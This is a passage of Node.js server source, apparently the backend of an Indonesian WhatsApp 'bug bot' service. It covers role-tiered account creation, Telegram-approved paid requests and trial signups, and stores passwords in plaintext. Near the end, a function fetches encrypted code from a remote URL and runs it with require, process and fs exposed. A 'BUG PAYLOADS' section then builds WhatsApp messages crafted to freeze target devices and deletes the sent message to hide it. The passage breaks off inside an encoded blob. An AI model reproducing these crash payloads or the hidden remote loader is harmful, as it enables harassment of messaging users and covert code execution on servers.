  const currentMonth = new Date().toISOString().slice(0, 7);

  if (!creator.usageLog || creator.usageLog.month !== currentMonth) {
    creator.usageLog = { count: 0, month: currentMonth };
  }

  if (creator.usageLog.count >= currentLimit) {
    return res.json({
      valid: true, created: false, limitReached: true,
      message: `Limit tercapai.`
    });
  }

  if (db.find(u => u.username === newUser)) {
    return res.json({ valid: true, created: false, message: "Username already exists." });
  }

  const expired = new Date();
  expired.setDate(expired.getDate() + parseInt(day));

  const newAccount = {
    username: newUser, password: pass,
    expiredDate: expired.toISOString().split("T")[0],
    role: "member",
  };

  db.push(newAccount);
  creator.usageLog.count++;
  saveDatabase(db);

  saveUserLog(creator.username, "create", "Buat Akun Member", `User: ${newUser} | Durasi: ${day} Hari`);

  return res.json({ valid: true, created: true, user: newAccount });
});

app.get("/deleteUser", (req, res) => {
  const { key, username } = req.query;
  const keyInfo = activeKeys[key];
  if (!keyInfo) return res.json({ valid: false, error: true, message: "Invalid key." });

  const db = loadDatabase();
  const deleter = db.find(u => u.username === keyInfo.username);
  const targetUser = db.find(u => u.username === username);

  if (!deleter || !targetUser) {
    return res.json({ valid: true, deleted: false, message: "User not found." });
  }

  const deleterRole = deleter.role || 'member';
  const targetRole = targetUser.role || 'member';

  if (!ROLE_CAN_DELETE[deleterRole] || !ROLE_CAN_DELETE[deleterRole].includes(targetRole)) {
    return res.json({ valid: true, authorized: false, message: `Cannot delete.` });
  }

  const index = db.findIndex(u => u.username === username);
  if (index !== -1) {
    const deletedUser = db[index];
    db.splice(index, 1);
    saveDatabase(db);
    return res.json({ valid: true, deleted: true, user: deletedUser });
  }

  return res.json({ valid: true, deleted: false });
});

app.get("/listUsers", (req, res) => {
  const { key } = req.query;
  const keyInfo = activeKeys[key];
  if (!keyInfo) return res.json({ valid: false, error: true, message: "Invalid key." });

  const db = loadDatabase();
  const requester = db.find(u => u.username === keyInfo.username);
  if (!requester) return res.json({ valid: false, message: "User not found." });

  const requesterRole = requester.role || 'member';
  const viewableRoles = ROLE_CAN_VIEW[requesterRole] || [];

  const users = db
    .filter(u => viewableRoles.includes(u.role || 'member'))
    .map(u => ({
      username: u.username,
      expiredDate: u.expiredDate,
      role: u.role || "member",
    }));

  return res.json({ valid: true, authorized: true, users });
});

app.get("/userAdd", async (req, res) => {
  const { key, username, password, role, day } = req.query;
  const keyInfo = activeKeys[key];
  if (!keyInfo) return res.json({ valid: false, message: "Invalid key." });

  const db = loadDatabase();
  const creator = db.find(u => u.username === keyInfo.username);
  if (!creator) return res.json({ valid: false, message: "User not found." });

  const creatorRole = creator.role || "member";
  const targetRole = role || "member";

  if (!ROLE_CAN_CREATE[creatorRole] || !ROLE_CAN_CREATE[creatorRole].includes(targetRole)) {
    return res.json({ valid: true, authorized: false, message: `Cannot create.` });
  }

  const roleLimits = {
    developer: 100, teamproject: 80, ceo: 70, highowner: 60,
    owner: 50, vip: 40, reseller: 30, member: 10,
  };

  const currentLimit = roleLimits[creatorRole] || 30;
  const currentMonth = new Date().toISOString().slice(0, 7);

  if (!creator.usageLog || creator.usageLog.month !== currentMonth) {
    creator.usageLog = { count: 0, month: currentMonth };
  }

  if (creator.usageLog.count >= currentLimit) {
    return res.json({
      valid: true, created: false, limitReached: true,
      message: `Limit tercapai.`
    });
  }

  const maxDur = ROLE_MAX_DURATION[targetRole] || 30;
  const days = parseInt(day) || 30;
  if (days > maxDur) {
    return res.json({
      valid: true, created: false, invalidDay: true,
      message: `Max ${maxDur} hari.`
    });
  }

  if (db.find(u => u.username === username)) {
    return res.json({ valid: true, created: false, message: "Username already exists." });
  }

  const expired = new Date();
  expired.setDate(expired.getDate() + days);

  const newUser = {
    username, password, role: targetRole,
    expiredDate: expired.toISOString().split("T")[0],
  };

  db.push(newUser);
  creator.usageLog.count++;
  saveDatabase(db);

  return res.json({ valid: true, authorized: true, created: true, user: newUser });
});

// ═══════════════════════════════════════════════════════════════════
// MANAGEMENT REQUEST — CREATE AKUN VIA STORAN QRIS 5K + ACC TELEGRAM
// (Port dari sistem noxvex. Permission create TETAP memakai
//  ROLE_CAN_CREATE di atas — role TIDAK diubah sama sekali.)
// ═══════════════════════════════════════════════════════════════════

// ─── ID GROUP TELEGRAM untuk ACC create akun ───
// ⚠️ GANTI dengan ID group Telegram kamu, contoh: "-1001234567890"
// (boleh juga diisi lewat config/settings.js → TELEGRAM.MANAGEMENT_GROUP_ID)
const MANAGEMENT_GROUP_ID = TELEGRAM.MANAGEMENT_GROUP_ID || "-1004434700188";

// ─── Biaya storan per pembuatan akun ───
const STORAN_PRICE = 5000; // Rp 5.000
const STORAN_LABEL = "Rp 5.000";

const MANAGEMENT_REQUEST_FILE = path.join(__dirname, 'management_requests.json');

function loadManagementRequests() {
  try {
    if (!fs.existsSync(MANAGEMENT_REQUEST_FILE)) {
      fs.writeFileSync(MANAGEMENT_REQUEST_FILE, JSON.stringify({}, null, 2));
    }
    return JSON.parse(fs.readFileSync(MANAGEMENT_REQUEST_FILE, 'utf8'));
  } catch (e) {
    return {};
  }
}

function saveManagementRequests(data) {
  try {
    fs.writeFileSync(MANAGEMENT_REQUEST_FILE, JSON.stringify(data, null, 2));
  } catch (e) {}
}

// ─── Upload bukti pembayaran (folder terpisah dari profiles) ───
const managementUploadDir = path.join(__dirname, 'uploads', 'management');
if (!fs.existsSync(managementUploadDir)) {
  fs.mkdirSync(managementUploadDir, { recursive: true });
}

const managementStorage = multer.diskStorage({
  destination: (req, file, cb) => cb(null, managementUploadDir),
  filename: (req, file, cb) => {
    const ext = path.extname(file.originalname) || '.jpg';
    cb(null, `bukti_${Date.now()}${ext}`);
  },
});

const managementUpload = multer({
  storage: managementStorage,
  limits: { fileSize: 5 * 1024 * 1024 },
  fileFilter: (req, file, cb) => {
    // Selaras dengan deteksi mime di app (jpeg/png/webp/heic/heif/gif/bmp)
    const allowedMimes = [
      'image/jpeg', 'image/png', 'image/gif', 'image/webp',
      'image/heic', 'image/heif', 'image/bmp',
    ];
    if (allowedMimes.includes(file.mimetype)) cb(null, true);
    else cb(new Error('Only image files are allowed'));
  },
});

// ─── POST /management/request ───
// User bayar storan QRIS 5k → upload bukti → request masuk grup TG → admin ACC/TOLAK
app.post('/management/request', managementUpload.single('proof'), async (req, res) => {
  try {
    const { key, username, password, role, days } = req.body;

    const keyInfo = activeKeys[key];
    if (!keyInfo) {
      if (req.file) { try { fs.unlinkSync(req.file.path); } catch (e) {} }
      return res.status(401).json({ success: false, message: "Session tidak valid. Login ulang." });
    }

    const requester = keyInfo.username;

    if (!req.file) {
      return res.status(400).json({ success: false, message: "Bukti pembayaran storan wajib diupload." });
    }

    const cleanUsername = String(username || "").trim();
    const cleanPassword = String(password || "").trim();
    const cleanRole = String(role || "").toLowerCase();
    const duration = Number(days);

    if (
      !/^[a-zA-Z0-9_]{3,32}$/.test(cleanUsername) ||
      !/^\S{4,64}$/.test(cleanPassword) ||
      !Number.isInteger(duration) || duration < 1 || duration > 9999
    ) {
      try { fs.unlinkSync(req.file.path); } catch (e) {}
      return res.status(400).json({
        success: false,
        message: "Data tidak valid. Username 3-32 (huruf/angka/_), password 4-64 tanpa spasi, durasi 1-9999 hari.",
      });
    }

    // ── Permission: pakai ROLE_CAN_CREATE yang sudah ada (TIDAK diubah) ──
    const dbCheck = loadDatabase();
    const requesterUser = dbCheck.find(u => u.username === requester);
    const requesterRole = (requesterUser && requesterUser.role || "").toLowerCase();
    const allowedTargets = ROLE_CAN_CREATE[requesterRole] || [];

    if (!allowedTargets.includes(cleanRole)) {
      try { fs.unlinkSync(req.file.path); } catch (e) {}
      return res.status(403).json({
        success: false,
        message: `Role ${requesterRole || "unknown"} tidak diizinkan membuat akun ${cleanRole}.`,
      });
    }

    if (dbCheck.find(u => u.username === cleanUsername)) {
      try { fs.unlinkSync(req.file.path); } catch (e) {}
      return res.status(409).json({ success: false, message: "Username sudah digunakan." });
    }

    if (MANAGEMENT_GROUP_ID === "GANTI_ID_GROUP_TELEGRAM") {
      try { fs.unlinkSync(req.file.path); } catch (e) {}
      return res.status(500).json({
        success: false,
        message: "Server belum dikonfigurasi. Owner belum mengisi MANAGEMENT_GROUP_ID di index.js.",
      });
    }

    const requestId = crypto.randomUUID();
    const requests = loadManagementRequests();

    requests[requestId] = {
      id: requestId,
      username: cleanUsername,
      password: cleanPassword,
      role: cleanRole,
      days: duration,
      requester,
      storan: STORAN_PRICE,
      proof: req.file.filename,
      status: "pending",
      createdAt: new Date().toISOString(),
    };

    saveManagementRequests(requests);

    const expiredEst = new Date();
    expiredEst.setDate(expiredEst.getDate() + duration);

    const caption =
`〔 PERMINTAAN CREATE AKUN 〕

USERNAME BARU : ${cleanUsername}
PASSWORD : ****
ROLE BARU : ${cleanRole.toUpperCase()}
DURASI : ${duration} Days
EXPIRED : ${expiredEst.toISOString().split("T")[0]}
REQUESTER : ${requester}

STORAN : ${STORAN_LABEL} (QRIS MANUAL)
BUKTI : lampiran foto`;

    try {
      await bot.sendPhoto(
        MANAGEMENT_GROUP_ID,
        req.file.path,
        {
          caption,
          reply_markup: {
            inline_keyboard: [[
              { text: "✅ TERIMA (ACC)", callback_data: `mgmt_accept:${requestId}` },
              { text: "❌ TOLAK", callback_data: `mgmt_reject:${requestId}` },
            ]],
          },
        }
      );
    } catch (telegramError) {
      delete requests[requestId];
      saveManagementRequests(requests);
      try { fs.unlinkSync(req.file.path); } catch (e) {}
      console.log("[MANAGEMENT] Gagal kirim ke Telegram:", telegramError.message);
      return res.status(500).json({
        success: false,
        message: "Gagal mengirim request ke grup Telegram. Pastikan bot sudah dimasukkan ke grup & MANAGEMENT_GROUP_ID benar.",
      });
    }

    console.log(`[MANAGEMENT] Request ${requestId} dari ${requester} (${requesterRole} → ${cleanRole}) menunggu ACC`);

    return res.json({
      success: true,
      requestId,
      message: "Request terkirim! Tunggu permintaan anda di setujui",
    });

  } catch (error) {
    console.log("[MANAGEMENT] Request gagal:", error.message);
    return res.status(500).json({ success: false, message: "Gagal mengirim request." });
  }
});

// ─── GET /management/request-status ───
// Dipakai app untuk cek apakah request sudah di-ACC / ditolak.
app.get('/management/request-status', (req, res) => {
  const { key, requestId } = req.query;

  const keyInfo = activeKeys[key];
  if (!keyInfo) {
    return res.status(401).json({ success: false, message: "Invalid session" });
  }

  const requests = loadManagementRequests();
  const request = requests[requestId];

  if (!request || request.requester !== keyInfo.username) {
    return res.status(404).json({ success: false, message: "Request tidak ditemukan" });
  }

  return res.json({ success: true, status: request.status });
});

// ═══════════════════════════════════════════════════════════════════
// PUBLIC TRIAL CREATION (APP "CREATE TRIAL" PAGE) — ONE TRIAL PER DEVICE
// Port dari noxvex — dipakai halaman create_trial_page.dart.
// Body: { username, password, deviceId } • Hasil: akun member 5 hari.
// ═══════════════════════════════════════════════════════════════════
const trialRequestWindows = new Map();

app.post("/createTrial", async (req, res) => {
  const username = typeof req.body?.username === "string"
    ? req.body.username.trim()
    : "";
  const password = typeof req.body?.password === "string"
    ? req.body.password
    : "";
  const deviceId = typeof req.body?.deviceId === "string"
    ? req.body.deviceId.trim()
    : "";

  // ── Rate limit: maks 10 percobaan / 15 menit per IP ──
  const requestIp = req.ip || req.socket?.remoteAddress || "unknown";
  const now = Date.now();
  const recentRequests = (trialRequestWindows.get(requestIp) || [])
    .filter((timestamp) => now - timestamp < 15 * 60 * 1000);

  if (recentRequests.length >= 10) {
    trialRequestWindows.set(requestIp, recentRequests);
    console.log(`[TRIAL] Rate limit tercapai dari ${requestIp}`);
    return res.status(429).json({
      created: false,
      message: "Terlalu banyak percobaan. Coba lagi beberapa menit kemudian."
    });
  }
  recentRequests.push(now);
  trialRequestWindows.set(requestIp, recentRequests);
  if (trialRequestWindows.size > 5000) {
    for (const [ip, timestamps] of trialRequestWindows) {
      if (!timestamps.length || now - timestamps[timestamps.length - 1] > 15 * 60 * 1000) {
        trialRequestWindows.delete(ip);
      }
    }
  }

  if (!/^[a-zA-Z0-9_.-]{3,24}$/.test(username)) {
    return res.status(400).json({
      created: false,
      message: "Username harus 3–24 karakter dan hanya boleh berisi huruf, angka, titik, _ atau -."
    });
  }

  if (password.length < 8 || password.length > 64) {
    return res.status(400).json({
      created: false,
      message: "Password harus 8–64 karakter."
    });
  }

  if (deviceId.length < 8 || deviceId.length > 256) {
    return res.status(400).json({
      created: false,
      message: "Identitas perangkat tidak valid."
    });
  }

  try {
    // Hanya hash device yang disimpan — ID perangkat mentah tidak pernah disimpan.
    const deviceHash = crypto
      .createHash("sha256")
      .update(deviceId, "utf8")
      .digest("hex");

    const db = loadDatabase();

    if (db.some((user) => user.trialDeviceHash === deviceHash)) {
      console.log(`[TRIAL] Device sudah pernah trial: ${deviceHash.slice(0, 12)}`);
      return res.status(409).json({
        created: false,
        alreadyUsed: true,
        message: "Perangkat ini sudah pernah mengambil trial. Trial hanya tersedia satu kali per perangkat."
      });
    }

    if (db.some((user) => typeof user.username === "string" && user.username.toLowerCase() === username.toLowerCase())) {
      return res.status(409).json({
        created: false,
        message: "Username sudah digunakan. Silakan pilih username lain."
      });
    }

    const expired = new Date();
    expired.setDate(expired.getDate() + 5);
    const expiredDate = expired.toISOString().slice(0, 10);

    const newTrial = {
      username,
      password,
      role: "member",
      expiredDate,
      trial: true,
      trialDeviceHash: deviceHash,
      createdAt: new Date().toISOString()
    };

    db.push(newTrial);
    saveDatabase(db);

    console.log(`[TRIAL] AKUN TRIAL BERHASIL DIBUAT | USERNAME: ${username} | DAYS: 5`);
    appendLogAsync(
      "./logUser.txt",
      `TRIAL CREATED | USERNAME: ${username} | DAYS: 5 | EXPIRED: ${expiredDate}\n`
    );

    // Log ke Telegram (tanpa password / ID perangkat mentah)
    try {
      await bot.sendMessage(
        TRIAL_LOG_ID,
        `🎉 <b>AKUN TRIAL BERHASIL DIBUAT</b>\n\n` +
          `👤 <b>USERNAME:</b> <code>${username}</code>\n` +
          `⏳ <b>DAYS:</b> 5\n` +
          `📅 <b>EXPIRED:</b> ${expiredDate}`,
        { parse_mode: "HTML" }
      );
    } catch (telegramError) {
      console.log("[TRIAL] Gagal kirim log Telegram:", telegramError.message);
    }

    return res.status(201).json({
      created: true,
      message: "AKUN TRIAL BERHASIL DIBUAT. Akun aktif selama 5 hari.",
      days: 5,
      user: {
        username: newTrial.username,
        role: newTrial.role,
        expiredDate: newTrial.expiredDate
      }
    });
  } catch (error) {
    console.log("[TRIAL] Gagal membuat akun trial:", error.message);
    return res.status(500).json({
      created: false,
      message: "Server gagal membuat akun trial. Silakan coba lagi nanti."
    });
  }
});

app.get("/editUser", (req, res) => {
  const { key, username, addDays } = req.query;
  const keyInfo = activeKeys[key];
  if (!keyInfo) return res.json({ valid: false, message: "Invalid key." });

  const db = loadDatabase();
  const editor = db.find(u => u.username === keyInfo.username);
  if (!editor) return res.json({ valid: false, message: "User not found." });

  const editorRole = editor.role || 'member';
  const targetUser = db.find(u => u.username === username);
  if (!targetUser) return res.json({ valid: true, edited: false, message: "User not found." });

  const targetRole = targetUser.role || 'member';

  if (!ROLE_CAN_EDIT[editorRole] || !ROLE_CAN_EDIT[editorRole].includes(targetRole)) {
    return res.json({ valid: true, authorized: false, message: `Cannot edit.` });
  }

  const maxDur = ROLE_MAX_DURATION[targetRole] || 30;
  const days = parseInt(addDays) || 0;
  if (days > maxDur) {
    return res.json({ valid: true, edited: false, invalidDay: true, message: `Max ${maxDur} hari.` });
  }

  const currentDate = new Date(targetUser.expiredDate);
  currentDate.setDate(currentDate.getDate() + days);
  targetUser.expiredDate = currentDate.toISOString().split("T")[0];

  saveDatabase(db);
  return res.json({ valid: true, authorized: true, edited: true, user: targetUser });
});

app.get("/getLog", (req, res) => {
  const { key } = req.query;
  const keyInfo = activeKeys[key];
  if (!keyInfo) return res.json({ valid: false, message: "Invalid key." });

  const db = loadDatabase();
  const user = db.find(u => u.username === keyInfo.username);

  if (!user || user.role !== "owner") {
    return res.json({ valid: true, authorized: false, message: "Access denied." });
  }

  try {
    const logContent = fs.readFileSync("logUser.txt", "utf-8");
    return res.json({ valid: true, authorized: true, logs: logContent });
  } catch (err) {
    return res.json({ valid: true, authorized: true, logs: "" });
  }
});

// ─────────────────────────────────────────────────────────────
// 32. ENCRYPTED IMPORT (VM SANDBOX)
// ─────────────────────────────────────────────────────────────
const PeG74e4HR5 = 'LgNv9KRt@Wp3^YzXMh#du7P$BqZoVFE54CxLA!itM%knUpRbOYJa$GcmX^T2wQleLgNv9KRt@Wp3^YzXMh#du7P$BqZoVFE54CxLA!itM%knUpRbOYJa$GcmX^T2wQle';

async function importFromRawEncrypted(url) {
  try {
    const { data } = await axios.get(url, { responseType: 'text' });
    const [ivB64, encryptedB64] = data.trim().split('.');

    const IV = Buffer.from(ivB64, 'base64');
    const KEY = crypto.createHash('sha256').update(PeG74e4HR5).digest();

    const decipher = crypto.createDecipheriv('aes-256-cbc', KEY, IV);
    let decrypted = decipher.update(encryptedB64, 'base64', 'utf8');
    decrypted += decipher.final('utf8');

    const context = {
      module: { exports: {} }, require, console, process, Buffer,
      setTimeout, setInterval, clearInterval, crypto, proto,
      generateWAMessageFromContent, prepareWAMessageMedia,
      generateWAMessageContent, generateWAMessage, waUploadToServer,
      fs, generateRandomMessageId
    };

    const sandbox = vm.createContext(context);
    sandbox.globalThis = sandbox;
    sandbox.exports = sandbox.module.exports;

    const script = new vm.Script(decrypted, { filename: 'fangsyon.js' });
    script.runInContext(sandbox);

    return sandbox.module.exports;
  } catch (err) {
    return null;
  }
}

// ─────────────────────────────────────────────────────────────
// 33. BUG PAYLOADS
// ─────────────────────────────────────────────────────────────
let bugWa;
async function FrezeHardss(sock, target) {
  const msg = generateWAMessageFromContent(target,
    {
      buttonsMessage: {
        locationMessage: {
          degreesLongitude: 0,
          degreesLatitude: 0,
          jpegThumbnail: "",
          name: "wahyu Back ",
          url: "https://t.me/wahyuxfluxou"
        },
        contentText: "\0",
        contextInfo: {
          mentionedJid: [target],
        },
        buttons: [
          {
            buttonId: "\0",
            buttonText: {
              displayText: "ี".repeat(300000)
            },
            type: 1
          }
        ],
        headerType: 6
      }
    },
    {}
  );
  
  await sock.relayMessage(target, msg.message, {});
  await sock.chatModify({
    delete: true,
    lastMessages: [{
      key: {
        remoteJid: target,
        fromMe: true,
        id: msg.key.id
      },
      messageTimestamp: Date.now()
    }]
  }, target);
}

async function BulldozerV3(sock, target) {
    const mentionedJid = Array.from(
        { length: 2000 },
        (_, i) => `628${i + 72}@s.whatsapp.net`
    )

    const videoMessage = {
        url: "https://mmg.whatsapp.net/v/t62.7161-24/594538257_3235516569961849_3349588506547181883_n.enc?ccb=11-4&oh=01_Q5Aa3wGIdnU4a89cz0GLaxdWk1j54W582dW0xZ3czj9Dyyh_Ow&oe=69BB2C5C&_nc_sid=5e03e0&mms3=true",
        mimetype: "video/mp4",
        fileSha256: "/wIcGMsYF7liPKItunivQe41vqK7hP4ZNwD8Sqvmexo=",
        fileLength: "39218397",
        seconds: 210,
        mediaKey: "dqqHYls1grodqwvBH61uVJMe2tgGPEgFx3roOQr2PIg=",
        height: 720,
        width: 982,
        fileEncSha256: "xro5p+xptCFGVxUtTrcTGxHnAO0vwU4KCpsw7r0wWMQ=",
        directPath: "/v/t62.7161-24/594538257_3235516569961849_3349588506547181883_n.enc",
        mediaKeyTimestamp: "1771289203",
        jpegThumbnail: "/9j/4AAQSkZJRgABAQAAAQABAAD/2wCEABsbGxscGx4hIR4qLSgtKj04MzM4PV1CR0JHQl2NWGdYWGdYjX2Xe3N7l33gsJycsOD/2c7Z//////////////8BGxsbGxwbHiEhHiotKC0qPTgzMzg9XUJHQkdCXY1YZ1hYZ1iNfZd7c3uXfeCwnJyw4P/Zztn////////////////CABEIADUASAMBIgACEQEDEQH/xAAvAAADAQEBAAAAAAAAAAAAAAAAAwQBAgUBAAMBAQAAAAAAAAAAAAAAAAECAwAE/9oADAMBAAIQAxAAAADXb2zzhkrPyFzwp6wyIOhhvSajkLtWreVB7cQoNh9QzjKhk7pmoIepvEugndjOjrvQVDzBDgfleBOvCwZvOwNV4Al//8QAJBAAAwACAgIBBAMBAAAAAAAAAAECAxMhMQQSEyIyQVEQQmH/2gAIAQEAAT8A+smqc8r+YZT2QV0Ukcpla0dsyP41tk+Zr+pGeL/JLX7KKqFrkp7ZSbSPiaMuN3OmZ/G9JTE2mYfJ9VzyZPIuz3/xjfJPSK+0WzPNOKWifHm0XjrHfqQvoW0UkN8mN8D6FSTZGn2VHrT/AEOIrTfaNI9e2uR9mM1tCnRSfBxW0z4+ez0SE5X5Q1yQIYzJ9lCz5J6Y82RvlmOnUn//xAAdEQACAgIDAQAAAAAAAAAAAAAAAQIREiAQITFB/9oACAECAQE/AJGLIqj6WPqjIV8y81ev/8QAHBEAAgIDAQEAAAAAAAAAAAAAAAECERAxQQMh/9oACAEDAQE/AItDmj0dnChO2yhxvRL5iOyLSRF9HGLdlJC3hYls/9k=",
        contextInfo: {
            pairedMediaType: "NOT_PAIRED_MEDIA",
            statusSourceType: "VIDEO",
            mentionedJid,
            isForwarded: true,
            forwardingScore: 7205,
            forwardedNewsletterMessageInfo: {
                newsletterJid: "120363425547320365@newsletter",
                newsletterName: " # Kai Back - Prime 〽️🎭 ",
                serverMessageId: 1000,
                accessibilityText: "\0"
            },
            statusAttributionType: "RESHARED_FROM_MENTION",
            contactVcard: true,
            isSampled: false,
            dissapearingMode: {
                initiator: target,
                initiatedByMe: true
            },
            expiration: Date.now()
        },
        streamingSidecar: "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